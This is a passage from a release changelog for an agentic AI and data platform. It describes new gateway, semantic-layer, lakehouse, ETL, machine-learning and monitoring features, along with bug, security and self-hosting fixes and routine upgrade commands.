- **The semantic layer answers over HTTP.** A gateway key with the new
  `metrics` scope reaches `GET /api/v1/metrics` and
  `POST /api/v1/metrics/query`: the governed metric definitions, and answers
  compiled from them, without an agent or a model in between. A key names the
  semantic models it may read, or reads every one its owner can. The row cap
  is the instance's, and a truncated answer says so rather than quietly
  returning a full page — the compiler's own default limit used to make a
  complete page look like an incomplete one.
- **A semantic cache in front of the gateway.** A key can switch on a cache
  that matches on the **meaning** of a question rather than its bytes, so the
  same question asked twice is answered once. It is **off unless a key turns
  it on**: a cache that answers a question with a nearly identical question's
  answer is a correctness risk nobody should inherit by upgrading. An entry
  belongs to one owner, one target and one system instruction, so no answer
  crosses a user, an agent, or a differently instructed run of the same
  agent. A conversation with a history is never cached — "and for Europe?"
  means nothing without what came before it — and neither is a turn above
  the temperature ceiling or an answer that reached for a tool, which read
  something live. Every reply says `X-Gateway-Cache: hit | miss | skip |
off`, a hit reports zero usage because it spends nothing at the provider,
  and the owner can see every stored question and empty the cache from the
  same card. Similarity, lifetime and the temperature ceiling are the
  instance's to set under **Admin → Developer runtime**.

### Slack talks to agents, not just the analyst

- **A route per slash command.** `/ask` can stay the AI Analyst while
  `/support` is an agent. A command with no route still reaches the
  workspace's analyst, so nothing changed for an existing installation until
  it adds a row.
- **@mentions and direct messages answered in thread.** A second endpoint
  (`/api/slack/events`) takes Slack's Events API, verifies the signature over
  the raw body before parsing anything, acknowledges inside Slack's three
  seconds, and posts the answer into the question's own thread with the
  workspace's bot token. Retries are acknowledged and dropped rather than
  answered three times. Teams is deliberately not here: an Outgoing Webhook
  must answer in about five seconds and an agent turn takes thirty to ninety.

### The ETL editor stops asking you to type

- **Every source and target is picked from what the platform knows.**
  Lakehouse sources and targets get hierarchical schema-then-table pickers;
  the Data Catalog is a source, browsed by catalog, then asset; connections,
  datasets, pipelines, models and warehouse tables all come from dropdowns.
  A menu entry now provably produces a node of its own type — a "Lakehouse
  table" source used to fall through to a Custom Python node.
- **Icons in the menus**, so a source, a transform and a target read at a
  glance rather than by reading.

### Fixes

- **The AI Analyst's question box no longer scrolls off the page.** It was the
  one full-height route that never pinned its height, so the page grew to the
  length of the whole analysis and the composer sat at the bottom of the
  document instead of the bottom of the screen. On a real thread it was 12,944
  pixels down. Every full-height page now takes its height from one place, and
  that height is measured rather than assumed — the constant each page used to
  subtract was wrong whenever the session-restore banner was up, and two pages
  had the wrong constant even without it.

### Getting it running

- **`setup.sh --all` and `setup.ps1 -All` start what `--profile all` starts.**
  The README called both "everything", and they were not the same: the
  scripts started three profiles (renderer, JS sandbox, notebook runtime)
  while Compose's `all` started five, so a scripted install had no lakehouse
  catalog and no Spark cluster. Both scripts now take `--lakehouse` /
  `-Lakehouse` and `--spark` / `-Spark`, `--all` includes them, and each says
  what `.env` still has to name for the service to be used. A test pins the
  parity. The README, INSTALL and DEPLOYMENT guides describe the five, and
  the README's feature table and scorecard now carry what landed since 1.4.0:
  column-level lineage, continuous pipelines, chaining to SQL models and ML,
  Spark queries, policies by tag, incremental backups; two stale migration
  counts were corrected.
- **The sidebar is the whole product in eight groups**, collapsible and
  remembered per browser, with the group holding the current page opened for
  you.
- **Kubernetes runbooks for AWS, GCP, Azure and OCI** — the actual commands
  for the cluster, the registry, the secrets, the ingress and the
  certificate on each, plus the seven checks that prove an install works and
  a table of what to do when one fails. In `docs/DEPLOYMENT.md` and on the
  in-app Self-hosting page.

---

## 1.4.0 — 2026-09-06

**The platform opens outward: an AI gateway in, Iceberg out, streams and
scanned documents read, and the data watched.** Ten commits and 96 files
close the gaps a 2026 buyer would list against the hosted platforms: an
OpenAI-compatible endpoint that puts your agents and models behind one key,
data monitors that learn a table's rhythm and open incidents when it breaks,
AI functions inside SQL, a vision model reading scanned PDFs into knowledge
bases, Kafka, Kinesis and Pub/Sub as pipeline sources, and Apache Iceberg
catalogs mounted as lakehouse schemas or written to. Seven migrations — run
`npx supabase db push` after upgrading (the setup scripts and the Kubernetes
installer apply them for you).

### The AI gateway

- **One door for every client.** `/api/v1/chat/completions` and
  `/api/v1/models` speak the OpenAI protocol, so an SDK, an IDE plugin, an
  evaluation harness or another agent points at `https://<your host>/api/v1`
  with a **gateway key** and talks to a saved agent — its prompt, tools,
  knowledge and guardrails — or to a connected model directly. Streaming
  included; the completion carries the trace id, the fallback model if one
  was used, the citations and the tool calls the agent made.
- **Keys reach what their owner could reach by hand.** Minted under
  **Integrations → LLM Gateway → API access**, a key carries scopes (agents,
  models), an agent allow-list, `provider/model` patterns, a per-key rate
  limit, a monthly budget attributed on every trace, and an expiry. Every call
  runs as the owner under the owner's IAM model rules, budgets, traces and
  audit trail; a key's configuration changes are audited, its use is traced.
- **Fallback that never lies mid-answer.** A key's ordered fallback chain, then
  the instance-wide chain, are tried when a provider fails with 402, 408, 425,
  429 or a 5xx — never after the first token has been sent.

### Data monitors

- **Standing checks on any table**, under **Data & BI → Data monitors**:
  freshness, row volume, schema, nulls, uniqueness and custom SQL, on
  lakehouse tables and connected warehouses alike, hourly, daily, weekly or
  on a cron expression, claimed by clock so replicas never run one twice.
- **Baselines instead of thresholds.** A volume check learns the table's rhythm
  and alerts a configurable number of standard deviations from it; a schema
  check remembers the columns it saw and names what changed.
- **Incidents, not log lines.** The first failing run opens an incident and
  notifies you in-app and on any connected channel; further failures extend
  it and count occurrences; Acknowledge marks it seen and Resolve closes it by
  hand. An agent asks `data_health` before it trusts a table.

### AI in SQL

- **Seven functions inside a lakehouse statement**: `ai_complete`,
  `ai_classify`, `ai_extract`, `ai_sentiment`, `ai_summarize`, `ai_translate`
  and `ai_filter`, with the model as an optional last argument. A statement
  runs in two passes — the engine collects the distinct inputs, the model
  answers them, the engine finishes — so a GROUP BY over a million rows with a
  hundred distinct categories costs a hundred calls, not a million.
- **Answers are cached and calls are capped.** A durable cache keyed on the
  function, the inputs and the model reuses an answer for thirty days; a
  statement that would exceed the per-statement call cap is refused before
  the first call, with the count. Every call runs as the user under the IAM
  model rules and budget, and is traced under **AI SQL**.
- **A Data Prep step, too.** An **AI column** step in the visual Data Prep
  studio compiles to the same functions on the lakehouse, so a wrangling flow
  can classify or extract without leaving the canvas.

### Document intelligence

- **Scanned PDFs and images are read, not skipped.** A PDF whose pages are
  pictures, and any image file, is rendered in the browser and transcribed by
  the instance's vision model as the uploading user: the IAM model rules
  apply, the budget applies, each page leaves a trace under **Document OCR**
  and each batch a `kb.document.ocr` audit event with the page range, the
  model and the cost. The document keeps `[page N]` markers so a citation can
  say where.

### Streaming sources

- **Kafka, Kinesis and Pub/Sub as ETL sources.** A Kafka or Redpanda topic
  (and Confluent, MSK and Event Hubs), an Amazon Kinesis stream or a Google
  Pub/Sub subscription is read in micro-batches on the pipeline's own
  schedule, from where the previous run durably loaded: at-least-once, never
  lost, with the merge target deduplicating a replayed batch. Offsets per
  partition and sequence numbers per shard live in the platform's own
  watermark store; nothing is committed to the broker, and a preview moves
  nothing.
- **Credentials by name, hosts by allow-list.** The node names the secrets
  holding its SASL, AWS or service-account credentials, resolved as the owner
  at run time; a broker not on the sandbox egress allow-list refuses the run
  before it starts, naming the host.

### Iceberg interop

- **An Iceberg REST catalog becomes lakehouse schemas.** Register a catalog
  (Lakekeeper, Polaris, Nessie, Glue, Unity Catalog, Snowflake Open Catalog)
  under **Lakehouse → Iceberg**, mount a namespace, and its tables are
  read-only views in a schema with an owner and IAM shares — the statement
  guard, the listing, BI, the analyst and the agents see them like any other
  table, and nothing is copied. Refresh brings the views level.
- **Publish and import.** A lakehouse table is written into a catalog namespace
  as an Iceberg table, or an Iceberg table is imported as a real DuckLake
  table; both check ownership and audit the catalog, namespace, table and row
  count. The catalog is probed before it is saved, attaches when the engine
  boots, and a dead endpoint is noted on its row and retried on a backoff
  instead of blocking anyone.

### Also

- **The acknowledgements credit what actually runs**: the Python inside the
  runtime and document images, the DuckDB extensions, the containers beside
  the app and the sample datasets' provenance, every claim traced to the code
  that imports the package and every link fetched.

### Upgrading

```bash
git pull
npm install
npx supabase db push                                 # 7 migrations
docker compose --profile all up -d --build           # rebuilds the notebook runtime image too
```

The notebook runtime image gained the Kafka, Kinesis and Pub/Sub clients, so
rebuild it; `--profile all` does. Nine environment variables are new, all
optional with working defaults, and every one is also a setting under
**Admin → Developer**: the gateway's rate limit and fallback chain, the
monitor sweep size and anomaly sigma, the AI SQL call cap, default model
and cache lifetime, and the document vision model and page cap. The Iceberg
features need the engine's `iceberg` extension, which the app installs on
boot; an instance that cannot download it still runs the lakehouse and says
the extension is missing where a catalog would be used.

## 1.3.0 — 2026-09-05

**The data half grows up, and gets a machine-learning platform on top.** Sixty-two
commits and 330 files, the largest release since 1.0. AgentSwarms now ships its
own lakehouse (DuckDB over Parquet in your bucket, with a transactional
catalog), ETL pipelines that feed it, no-code machine learning that trains on
it, and decision provenance that ties every answer to the snapshot it read.
Around those: web-crawl and Confluence knowledge sources, Jira and Zendesk
datasets, Azure Blob lakes, local embedding models, a production server that
uses every core, a Kubernetes path proven on a real cluster, backups that prove
they restore, and a README half the size. Twenty-seven migrations — run
`npx supabase db push` after upgrading (the setup scripts and the Kubernetes
installer apply them for you).

### The lakehouse

- **A columnar warehouse built in.** DuckDB as the engine, a Postgres catalog for
  transactions, zstd Parquet in your own object storage. Compute is per-request
  and stateless, so replicas behind a load balancer share storage instead of
  sharding it, and a losing concurrent commit is retried rather than failed.
  Browse schemas, tables, columns and snapshots under **Data & BI → Lakehouse**;
  query with governed SQL or plain language; read any table as of a snapshot.
- **Warehouse features that matter on one node.** Partitioning for scan pruning,
  a result cache keyed on the catalog snapshot so a write invalidates it rather
  than a timer, `EXPLAIN` with rows scanned, materialized views rebuilt on a
  schedule in one commit, memory limits with spill to disk, and hourly
  compaction that merges small files and expires old snapshots. Mount a data
  lake as a read-only schema and join raw Parquet, CSV and JSON in place.
- **One chokepoint for governance.** Every statement is classified and
  access-checked before the engine sees it, and row filters and column masks
  are applied by rewriting the query's parse tree, so a CTE or an alias cannot
  route around them. The lakehouse registers as a warehouse with no credentials
  to enter, so BI, the AI Analyst and agents reach it immediately.
- **It says when its data is gone.** A table whose Parquet no longer exists
  reported its catalogued row count; it now reports the missing files, and a
  browse renders what a missing file means instead of a raw S3 404.

### ETL pipelines

- **Move data between systems**, under **Data & BI → ETL Pipelines**: a visual
  canvas with the compiled Python one toggle away, a full code mode, and AI
  generate and refine on your own model. Object storage, databases,
  change-data-capture from Postgres logical slots, HTTP APIs, webhook ingest,
  the lakehouse and custom Python in; object storage, databases, native
  Snowflake, BigQuery and Databricks, and the lakehouse out, with replace,
  append and merge.
- **Operability from the first run.** Cron schedules with real timezone math, a
  retry ladder with backoff, overlap guards, run chaining, engine-managed
  incremental watermarks, per-target schema-drift policy, quality gates that
  fail, warn or drop rows, per-node data preview, version history with
  restore, and per-pipeline alert policy. Runs execute on the sandboxed
  runtime; credentials reach process memory only. Every successful load
  re-crawls its destination so new tables appear everywhere.
- **Transforms are configured, not hand-typed.** The visual editor's transform
  nodes take structured input instead of asking for their own syntax, and a
  failure in the data stack names what went wrong before it costs a run.

### Machine learning

- **No-code models on lakehouse tables**, under **Data & BI → ML Models**. Pick a
  table and a goal — predict a column, forecast a series, find groups, find
  anomalies, recommend items — and a sandboxed trainer profiles the data,
  prepares it (filters, imputation, encoding, free text as features), tries
  several algorithms under a time budget with optional hyperparameter search,
  and keeps the best with its metrics, leaderboard, permutation importance and
  a passport: lakehouse snapshot, decision id, artifact digest.
- **A registry, not a notebook.** Versions with candidate, production and
  archived stages; compare versions side by side; a model card assembled from
  the registry rows; scheduled retraining that promotes only when better; drift
  measured against the training distribution on every batch, with an alert
  above a threshold you set; GPUs requested per training job on Docker or
  Kubernetes.
- **Used from everywhere.** Batch predictions written back as lakehouse tables,
  a try-it panel, the `ml_predict` agent tool with notes that say what each
  column means, forecasts and forecast-basis alerts on BI dashboards through one
  shared forecaster, and a scoped public API with per-model `mlk_` keys.
- **The trainer says when a score could mislead.** Possible leakage (a feature
  that predicts the target on its own), a lopsided class that makes accuracy a
  do-nothing baseline, a regression with no signal, a category or time column
  that would decide a distance alone, an anomaly rate that is a setting, a
  rating scale used as strength, and forecasts with an incomplete first or last
  period, empty periods, a one-point holdout or projections below zero. Each
  warning sits on the version, in the compare view, in the model card and in
  the agent tool's notes.
- **A forecast says what a period is.** The period is chosen in the wizard
  (hourly to quarterly, or inferred), an incomplete last period is dropped, a
  moving average rivals the flat baseline, and the page, the tool and the API
  state the period, the aggregation and the method.
- **Data preparation reaches the lakehouse.** The visual Data Prep studio reads
  lakehouse tables in place and saves a flow as a lakehouse table (a
  materialized view on a schedule), which is the way to wrangle a training set.

### Decision provenance

- **One id per answer.** Every chat turn, swarm run and dashboard refresh
  carries a decision id across the model calls, data reads, cost and approvals
  it made, plus the lakehouse snapshot it saw, so "where did this number come
  from?" has one key to assemble.
- **Take the evidence with you, and check it later.** A signed **Answer
  Passport** export; **Replay** that re-runs the recorded queries against the
  original snapshot and against today; and a retention floor so a shorter trace
  window cannot destroy the evidence.
- **Replay tells tampering from non-determinism.** It no longer accuses every
  lakehouse read, measures whether a query answers the same way twice before
  blaming the record, and answers "does this still hold?" for warehouses that
  cannot answer "was the record faithful?".
- **A deleted account cannot rewrite the audit trail.** The hash chain survives
  user deletion instead of reporting itself broken.

### Knowledge bases and data sources

- **Feed a knowledge base from a website** discovered by sitemap or by following
  its links, re-checked on a schedule so an edited page is re-embedded and a
  removed one dropped. No credential needed.
- **Connect Confluence**, Cloud or Data Center, decided from the host.
- **See an Azure lake.** Blob Storage and ADLS Gen2 join the S3-compatible
  stores, with their own signature scheme.
- **Jira and Zendesk become datasets**, beside Google Sheets, Stripe, Shopify,
  HubSpot and Salesforce: 29 connectors in all.
- **Embed with the provider that is connected**, not an operator's OpenAI key,
  and with local models — Ollama and vLLM at their own vector widths — so an
  air-gapped install can search its own documents.
- **Deleting a knowledge base asks first.** Every document, chunk and connected
  source went on one click; agents wired to the base lost their knowledge in
  the same instant.

### Governance and security

- **Headless runs read as their owner.** Six reads in the tool registry let a
  scheduled run see more than the owner could by hand; they are scoped now, and
  a dashboard's alerts are evaluated as the dashboard's owner.
- **Agents' warehouse queries are governed and recorded** the way the UI's are:
  who ran it, against which connection, which tables it touched.
- **Data Prep sees shared datasets** and bills the warehouse work it runs to the
  right budget.
- **A browser cannot switch a destructive button back on.** Every confirmation
  in the app is enforced server-side.

### Deployment and operations

- **A production server that uses the machine.** `npm start` serves through
  `server.mjs`, one worker per CPU (`WEB_CONCURRENCY` to override), instead of
  Vite's single-threaded preview. On an 8-core host SSR went from 19 to 55
  requests per second.
- **Kubernetes, proven.** The fully self-hosted path — Supabase as pods, the app,
  the Office renderer, the JS sandbox, the lakehouse catalog, the cron job —
  came up on a real cluster, and then on one that is not this laptop; GPU
  placement and egress for the ML platform included. The runtime doc says
  plainly that kernel isolation on Kubernetes is the NetworkPolicy.
- **Spend the machine you bought.** The six compute knobs that lived in three
  places, two of them constants in TypeScript, are settings under Admin, and
  the sizing guide says what to set them to for ETL, the lakehouse and ML
  training.
- **Backups that prove they restore.** `npm run backup` captures the four
  stateful things a self-hosted install cannot regenerate — the application
  database, the lakehouse catalog, the lake bucket, the secrets — and
  `npm run restore -- <dir> --drill` restores them into a scratch target first.
- **The egress allow-list is generated, not tracked**, and the Kubernetes proxy
  config is level with Compose again. CI generates the route tree before
  type-checking, so it can pass.

### The product's face

- **Session restore**, contributed by @theniteshdev: a tab that closed or
  crashed mid-work is offered back on the next visit — "We found an unsaved
  session from your last visit" — with Restore Session and Start Fresh.
- **The dashboard, the tagline and the README admit the data half.** The
  landing dashboard counts lakehouse tables, semantic models and dashboards,
  the tagline reads "unified agentic AI and data platform", and the README is
  half its previous size with the same screenshots and install guide.
- **How it is built, in seven chapters** under `docs/engineering/`, and one
  worked scenario across the whole platform in `docs/END_TO_END_DATA_AND_AI.md`:
  three systems that disagree about revenue, seven planted defects, and the
  pipeline, metric, dashboard and policy that catch them.

### Upgrading

```bash
git pull
npm install
npx supabase db push                                 # 27 migrations
docker compose --profile all up -d --build           # rebuilds the notebook runtime image too
```

The notebook runtime image gained the machine-learning stack, so rebuild it;
`--profile all` does. The compose file adds a `lakehouse-catalog` Postgres
service with its own volume — it is one of the four things `npm run backup`
captures, so start backing it up. Ten environment variables are new and all
optional with working defaults: `ETL_TRIGGER_PER_MIN`,
`PROVENANCE_SIGNING_SECRET` (set it to sign Answer Passports),
`ML_TRAIN_MAX_ROWS`, `ML_TRAIN_TIME_BUDGET_MINUTES`, `ML_TRAIN_MEM_LIMIT_MB`,
`ML_MAX_CONCURRENT_TRAININGS_PER_USER`, `ML_PREDICT_MAX_ROWS`,
`ML_API_RATE_LIMIT_PER_MIN`, `ML_TRAIN_GPUS`, `ML_DRIFT_ALERT_PSI`. The
generated egress allow-list files are no longer tracked; a working tree that
showed them as modified will be clean after pulling.

---

## 1.2.2 — 2026-08-29

**A new default look, and a self-hosted install that actually starts.** Thirty-five
commits. The visible half is AgentSwarms Native — dark navigation chrome around a
light working pane — which is now the default theme. The half that matters more is
a cluster of Docker self-hosting failures that all reported themselves as
"Unauthorized" while the real error was a connection refused to a Supabase the
container could not reach. No migrations in this release.

### AgentSwarms Native

- **A new theme, and the default.** Dark navigation chrome around a light working
  pane — the pattern the Oracle and AWS consoles use. Navigation reads as a
  persistent frame while content sits on light surfaces, which is where dense
  tables, charts and long documents are easiest to read. Dark and light are
  untouched and still selectable.
- **One continuous chrome.** The first pass left a white seam where the sidebar
  met the top bar: a full-height right border drawn on a transparent element, so
  the translucent border colour composited against the page rather than against
  the chrome it was supposed to divide.

### Self-hosting

- **Every server-side Supabase call failed under Docker**, and said
  "Unauthorized" while doing it. Resolving the caller is the first thing those
  handlers do, so a `connect ECONNREFUSED 127.0.0.1:8000` surfaced as a rejected
  token. The containerized app now gets a Supabase URL it can actually reach.
- **Document generation failed the same way.** PowerPoint, Word and Excel export
  returned "Unauthorized" on a self-hosted install; server routes now resolve
  Supabase from the server URL.
- **`setup-selfhosted.sh` could not complete against a stock stack.** The
  migration step built its connection string without `sslmode`, so the Supabase
  CLI negotiated TLS against a containerized Postgres serving plaintext. A
  first-boot race is fixed alongside it.
- **The js-sandbox health check pointed at a port that is never bound.** The
  sandbox sits only on an internal Docker network, so the check reported "not
  answering yet" for a service that was working, and the host-dev instructions it
  printed could not work at all.
- **`.env` backups are ignored properly.** The existing rules covered `.env`,
  `.env.local` and `.env.*.local` — none of which match `.env.cloud.bak`,
  `.env.production.backup` or `.env.old.copy`. Those hold the same service-role
  and provider keys as `.env` itself and sat one `git add -A` away from being
  committed.

- **One command brings up every service.** Six of the seven services sit behind
  profiles, so a plain `docker compose up` deliberately starts the app alone —
  which left no single command for the whole stack short of naming all three
  profiles by hand. Every profiled service now also carries `all`, so
  `docker compose --profile all up -d --build` starts everything. A test fails
  if a service is ever added without it, because a profile that quietly stops
  meaning "all" breaks nothing and errors nowhere.

### Schema health check

- **An unapplied migration now says so.** A contributor pulls code expecting a
  column a recent migration added, never re-applies migrations, and PostgREST
  rejects the query — which until now surfaced as a broken page or an unhandled
  rejection with no hint that "run your migrations" is the fix.
- **Two layers of detection:** a proactive check on mount and a reactive fetch
  interceptor that catches the failure when it happens, deduped by table and
  column.
- **A modal that hands you the command.** The specific table and column issues
  found, with the migration filename and description where known, and three
  copyable commands — `supabase db push`, `migration up`, and a danger-styled
  `db reset`. Dismissing is session-scoped, because the problem has not gone away
  just because the modal did.
- **Mounted for every route, authenticated or not.** An unapplied migration can
  break the public landing page's queries as easily as a dashboard's.
- **Its limits are written down.** RLS-locked tables can false-negative and the
  curated check list is deliberately not exhaustive — see
  `docs/SCHEMA_HEALTH_CHECK.md`, which also records the two gotchas found testing
  it against a live project.

### Model selection

- **Pick a model from a list, not a text box.** Choosing a model meant typing an
  exact id into a free-text field, with a row of suggestions capped at 24 so a
  large catalogue would not become a wall of badges — which left an OpenRouter
  user with 24 chips and a text box in front of roughly 400 models.
- **Swarm nodes search the provider's real catalogue.** A node offered
  `MODEL_SUGGESTIONS`, a bundled hand-maintained list of about a dozen ids per
  provider, when the app already fetches the full list for the agent editor.
- **The same picker in the agent editor and prompt compare**, after an audit of
  every model picker in the app — most were already fine, since the BI selector
  has had search for a while and is shared by fourteen call sites.
- **"Browse registry" stopped failing with a validation error** — "expected
  object, received undefined", on every open.
- **The dropdown stopped wiping a registry pick.** The toast said "Selected Jamba
  Large 1.7" and the control fell back to "Select a model" one render later.

### Also

- **Read a web page without a third-party key.** `web_browse` was hidden from the
  model unless a Firecrawl key existed, and adding a URL to a knowledge base
  returned `FIRECRAWL_NOT_CONNECTED` — while `web_search`, its sibling, degraded
  to a free provider rather than disappearing. Both surfaces now have the same
  floor.
- **An instance-wide OpenRouter key counts as a connected provider in BI.** On an
  instance whose only provider was `OPENROUTER_API_KEY` in `.env`, the analyst's
  "New analyst" dialog said "Connect a model provider in Integrations" while agent
  chat and swarms called OpenRouter through that same key without complaint.
- **A resizable sidebar.** A drag handle on the right edge clamped to 200-400px,
  `Cmd/Ctrl+\` alongside the existing `Cmd/Ctrl+B`, and both the collapsed state
  and chosen width persisted to localStorage rather than to a cookie nothing read
  back. Dragging below 100px auto-hides it, VS Code style, and a Show/Hide toggle
  in the profile menu works without finding the header trigger.
- **Collapse hides the sidebar completely**, rather than leaving a 48px icon rail
  behind.
- **The Create Agent form survives an accidental dismissal.** Clicking outside the
  dialog unmounts the form entirely and threw away everything typed into it. Every
  field it manages — guardrails, tool toggles, MCP allow-lists, knowledge-base
  links, memory config, not just name and prompt — now round-trips through a
  sessionStorage draft.
- **Popovers stay inside the dialogs that were clipping them.** The Prompt Library
  popover in the Agent Builder lost the first characters of every title and its
  "Use this prompt" button could not be reached at all.

### Upgrading

No migrations and no new environment variables. To bring up the optional
services too, use `docker compose --profile all up -d --build`. The one thing to
know is that
**AgentSwarms Native is now the default theme**, so an installation where nobody
picked a theme explicitly will look different after this upgrade. Dark and light
are unchanged and still selectable.

---

## 1.2.1 — 2026-08-20

**What the app says when it does not know.** Eighty-two commits and 234 files,
and the largest share of them fix one bug in thirty-one different places: a read
that failed was being rendered as a fact. Zero MCP tools. No secrets in the
account. A healthy monitoring probe set. Grades awarded to comparisons that never
ran. None of those pages showed an error, which is exactly why the class
survived — a page that renders `0` looks like it worked. Alongside that, all
twenty-seven documentation pages were audited against the running product and
given search, and ten features landed. Three migrations — run
`npx supabase db push` after upgrading.

### Failed reads stop reporting as facts

- **An adversarial pass over thirty-one modules.** Every headline figure was
  recomputed independently from the database and compared against what the page
  claimed. That is the only way this class surfaces: the page renders cleanly,
  logs nothing, and the number is plausible.
- **A discarded read error is not an empty account.** Secrets, the skill library,
  notebooks, the prompt library, MCP servers and the model registry each answered
  a failed load by rendering the empty state — "you have none" — rather than "we
  could not tell". Each now distinguishes the two and offers a retry.
- **Nor is it a zero, a grade, or a clean bill of health.** The MCP page published
  `0` tools; the monitoring page reported healthy over a probe set it had failed
  to load; two lab pages awarded verdicts to work that never happened; the budgets
  page painted a failed read as "unprotected", which on a spend page reads as an
  instruction to act; and the audit log manufactured evidence of absence, which is
  the worst possible page to do it on.
- **The model registry argued for an action it did not need.** The sharpest form
  of the class — a failed count did not merely misreport, it talked an admin into
  running a sync.
- **Capped views say they are capped.** The analytics page reported a thousand
  traces as though they were the population, the trace log presented its page as
  the whole, and the analyst's 50-row cap could be hit silently. Aggregates still
  run in the database and the cap only trims what is displayed — now with
  disclosure.
- **One 403 stopped claiming "no providers connected" for a whole session**, in a
  shared module, so the fix lands on two pages.
- **The pages that held.** Written up at the same length as the ones that failed:
  /monitoring's refresh path, the trace log's failed-read handling, Web Embedding,
  and the AI Analyst under direct attack. A log that records only faults says
  nothing about where the ground is solid.

### Fixed

- **Every response from a conformant MCP server was unreadable**, reported as a
  server that "did not start in time". It had started; chasing why that message
  was wrong found three further defects.
- **An API key scoped to everything now says so.** Scope rendered as "· N tools"
  or as nothing at all, so the most powerful key on the page was the one with
  nothing written on it.
- **A swarm's deployed badge tracks whether traffic can actually arrive**, rather
  than whether a deploy was once clicked.
- **Importing an agent into a swarm stopped dropping the settings that restrict
  it.**
- **A retrieval that found nothing is a fact the model is now told**, instead of
  being passed over in silence.
- **"Crawled a minute ago" stopped being stamped on data loaded weeks earlier.**
- **A semantic model decertifies on every definition change**, not most of them.
- **The dashboard card headed "last 24h" describes the last 24 hours.**
- **The BI toolbar could not reach its last action** — twelve buttons, 1175px, in
  a nested non-wrapping flex item on a row that did wrap, which is why it survived
  inspection.
- **Provider-reported cost replaces the vendored price table** wherever the
  provider supplies it. Reported as "kimi k3 shows 0 cost", which it did on all
  116 runs: the model postdated the catalog, so the resolver was correctly
  answering that it had no price.
- **Four lint errors that were failing CI**, plus the reason nobody saw them —
  eslint was walking a gitignored agent worktree that CI never checked out.

### New

- **Slack, inbound.** The AI Analyst answers in the channel where the question was
  asked, with request signature verification — plus a settings tab, so a workspace
  can be configured without inserting a row by hand.
- **Import a dbt project.** Reads `target/manifest.json` and says plainly what
  could not come across, so months of existing model and column documentation do
  not have to be retyped into a form.
- **A pull request that breaks a metric definition now fails.** Git export already
  wrote every semantic model as JSON; nothing read those files back, so a broken
  governed metric surfaced later as a refusal at query time, in front of whoever
  asked the question rather than whoever made the change.
- **Generate a whole dashboard from a governed semantic model**, not only from
  source tables.
- **Export a dashboard as a branded PowerPoint deck** whose numbers are the
  dashboard's, with a per-visual checklist, a model picker and a free-text
  instruction field for tone and audience.
- **Synced data is filed under the source it came from**, and can be operated from
  there.
- **`@agentswarms/react`** — a React SDK alternative to iframe embeds, for host
  apps that want their own message rendering, their own theme, or programmatic
  control over the stream, citations and Visual-BI widgets.
- **One command from nothing to a running stack.** The self-hosted Supabase path
  was fully documented and fully manual — JWT secret, two signed keys, the
  storage-boot caveat, the extension preflight, five values wired into `.env` by
  hand. It is now scripted.
- **Chats can be renamed in place**, and a per-chat Tools menu turns on web search
  for one conversation without changing the agent.
- **Skills load on demand once they outgrow the prompt.** Below
  `SKILLS_INLINE_MAX_CHARS` (default 8000) nothing changes and bodies go inline as
  before; above it the prompt carries an index of names and summaries and the
  agent pulls the body it needs through a `use_skill` tool. Swarms are
  unaffected — the headless executor sends no skill ids.

### Documentation

- **Twenty-seven in-app pages audited against the running product**, and drift was
  the whole story: tab orders rearranged since they were written, sidebar groups
  renamed and left stale on eight pages, retrieval numbers that conflated two
  separate caps, an IAM console with seven tabs documented as six, four of eleven
  tools implicitly denied by a list that read as complete, and two shipped
  features — Image Playground and the MCP AI tab — with no page at all.
- **Twenty-eight tuning variables documented.** `.env.example` declares 98
  environment variables and 32 appeared on no page, which is the wrong way round
  for a self-hosted product. The key-rotation advice was corrected at the same
  time.
- **Scenario guides where there had only been field references.** Five swarm
  shapes and how each one fails, five RAG configurations by content type, one
  semantic model built end to end, sync versus async on the API page with the
  numbers that settle it, and the path from a spend spike to its cause.
- **Search across 27 pages and 378 headings**, and an on-this-page rail that lists
  subsections — 143 of them, 42% of every heading written, each already a working
  link and simply unreachable from the rail.
- **The on-this-page links now work after a client-side navigation.** Routes are
  lazily split, so the rail's one-shot scan ran before the new page had been
  committed, read the previous page's headings, and filled with links to ids that
  did not exist. It affected 26 of 27 pages.
- **Documentation stopped scrolling sideways on a phone**, gained a skip link so a
  keyboard reader is not tabbed past roughly thirty-three sidebar entries to reach
  the first word, prints without the app chrome, and respects reduced motion.
- **Two checkers keep it honest.** `npm run check:docs` over 28 pages and
  `npm run check:md-docs` over 18 files verify links, nav paths, environment
  variables and counts against the source — because every defect in this campaign
  came from drift rather than from careless writing, and prose review catches none
  of it.

### Security

- **Three injection paths closed in the agent and swarm code exporters.** The
  exporters turn a saved graph into a Python or TypeScript file the user is told
  to run, and a swarm can arrive from anyone as a dropped `.swarm.json` that is
  one click from the export menu — which makes every interpolated value
  untrusted. Numeric fields are coerced rather than pasted, labels are sanitised
  before they reach docstrings, and tool configs are redacted instead of being
  serialised with credentials intact.

### Known limits

- The 1.2.0 limits stand unchanged: a billion-row local import is not supported,
  an embedded analyst takes 30-95 seconds, and signed viewers are dashboard-only
  by design rather than by omission.
- The adversarial pass covered the thirty-one mapped modules. Streaming, tool
  calls and guardrails in Agent Chat were exercised only in part — a budget cap
  blocked live model turns during that module, and they are recorded as uncovered
  rather than left looking as though they passed.

---

## 1.2.0 — 2026-08-15

**A number you can defend.** The semantic layer stopped being a place to write
definitions and became a compiler that refuses to produce a wrong one. On top of
it sits a dedicated AI Analyst that shows every step it took — the SQL, the
result, its own check on that result — and a verification badge that expires
when the query underneath it changes. Dashboards and the analyst itself can now
be embedded per customer, each viewer seeing only their own rows. Fifteen
migrations — run `npx supabase db push` after upgrading.

### Semantic layer

- **A compiler that refuses to be wrong.** Declare a measure's grain, a table's
  primary key and a join's cardinality, and a query that would fan out is
  **refused at compile time**, naming the join and suggesting the fix. Every
  other tool answers that question with a number that is wrong because the join
  multiplied the rows.
- **Chasm traps resolved.** A multi-fact plan computes each fact at its own
  grain and joins the results, rather than joining the facts and hoping. INNER
  fanning joins keep their filtering scope through an EXISTS rewrite instead of
  double-counting.
- **Aggregate awareness.** Declare a rollup table and the compiler routes to it
  only when it can _prove_ the answer is identical — then discloses which table
  answered.
- **Row and column security that follows the viewer.** A grant carries a row
  filter and a field mask, enforced _before_ compilation so the filter becomes a
  governed IN-clause inside the SQL itself — identical on DuckDB and every
  warehouse. Filter values may be `{{user.attribute}}` tokens resolved per
  caller. An unresolvable token **refuses** the query rather than compiling an
  empty filter, because silent zero rows read as "there is no data".
- **Certification, versions and dependents.** Draft → certified → deprecated,
  with certification blocked until validation passes clean; trigger-written
  version snapshots with a structured diff and restore; and a view of every
